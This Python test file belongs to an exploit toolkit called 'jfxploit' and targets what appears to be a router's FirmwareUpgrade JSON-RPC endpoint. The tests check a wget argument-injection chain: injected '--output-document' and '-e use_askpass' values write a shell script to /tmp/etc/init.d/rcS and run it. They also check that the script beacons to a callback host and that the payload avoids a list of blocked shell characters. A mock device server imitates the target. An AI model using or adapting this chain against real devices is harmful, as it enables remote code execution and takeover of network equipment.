import json
import re
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from threading import Thread

import httpx

from jfxploit.core.models import Target
from jfxploit.exploits import f01_wget_askpass as f01


BLOCKED = ["&&", "||", ";", "\n", "\r", "&", "|", "`", "$(", "<", ">", "#", "(", ")", "{", "}", "[", "]", "%", "\\"]


def test_wget_urls_use_no_blocked_shell_characters():
    write = f01.wget_write_url("http://192.0.2.1:8080/payload/abc", "/tmp/etc/init.d/rcS")
    askpass = f01.askpass_url("/tmp/etc/init.d/rcS")
    assert write == "http://192.0.2.1:8080/payload/abc' --output-document=/tmp/etc/init.d/rcS '"
    assert "a' -e use_askpass=/tmp/etc/init.d/rcS 'http://127.0.0.1:1/x" == askpass
    for blocked in BLOCKED:
        assert blocked not in write
        assert blocked not in askpass


def test_helper_script_runs_actions_then_beacons_and_prints_credentials():
    script = f01.build_helper_script(
        ["echo one", "echo two"],
        "http://127.0.0.1:9999/beacon/token",
    ).decode()
    assert script.startswith("#!/bin/sh\n")
    assert "echo one" in script
    assert "echo two" in script
    assert "http://127.0.0.1:9999/beacon/token" in script
    assert script.index("echo two") < script.index("/pfrm2.0/bin/wget")
    assert script.endswith("printf 'user\\npass\\n'\n")


def test_run_rejects_invalid_helper_path_before_network():
    target = Target(
        host="127.0.0.1",
        port=9,
        helper_path="/tmp/helper;echo",
        callback_host="127.0.0.1",
    )
    result = f01.run(target, ["true"])
    assert not result.success
    assert "helper" in result.message.lower()


class MeshTargetHandler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length)
        request = json.loads(body)
        method = self.headers.get("RequestMethod")
        state = self.server.state
        state["calls"].append((method, request, self.headers.get("Cookie")))

        if method == "Login":
            reply = {"Result": "OK", "uid": "fake-uid"}
        elif method == "FirmwareUpgrade":
            firmware = request["firmwareFile"]
            if "--output-document=" in firmware:
                payload_url = firmware.split("'", 1)[0]
                target_path = re.search(r"--output-document=([^ ]+)", firmware).group(1)
                state["helper_path"] = target_path
                state["helper_script"] = httpx.get(
                    payload_url, timeout=5, trust_env=False
                ).content
            elif "use_askpass=" in firmware:
                beacon_url = re.search(
                    r"http://[^\s']+", state["helper_script"].decode()
                ).group(0)
                httpx.get(beacon_url, timeout=5, trust_env=False)
            reply = {
                "status": "ERROR",
                "jsonrpc": "2.0",
                "message": "Failed to download firmware or signature file",
            }
        else:
            reply = {"Result": "ERROR"}

        encoded = json.dumps(reply).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(encoded)))
        self.end_headers()
        self.wfile.write(encoded)

    def log_message(self, fmt, *args):
        pass


def test_run_completes_two_requests_and_waits_for_beacon():
    server = ThreadingHTTPServer(("127.0.0.1", 0), MeshTargetHandler)
    server.state = {"calls": []}
    Thread(target=server.serve_forever, daemon=True).start()
    target = Target(
        host="127.0.0.1",
        port=server.server_address[1],
        username="admin",
        password="admin",
        callback_host="127.0.0.1",
    )
    try:
        result = f01.run(target, ["echo inert"])
    finally:
        server.shutdown()
        server.server_close()

    assert result.success, result.message
    assert server.state["helper_path"] == "/tmp/etc/init.d/rcS"
    assert server.state["helper_script"].startswith(b"#!/bin/sh\n")
    assert [call[0] for call in server.state["calls"]] == ["Login", "FirmwareUpgrade", "FirmwareUpgrade"]
    assert all(call[2] == "uid=fake-uid" for call in server.state["calls"][1:])
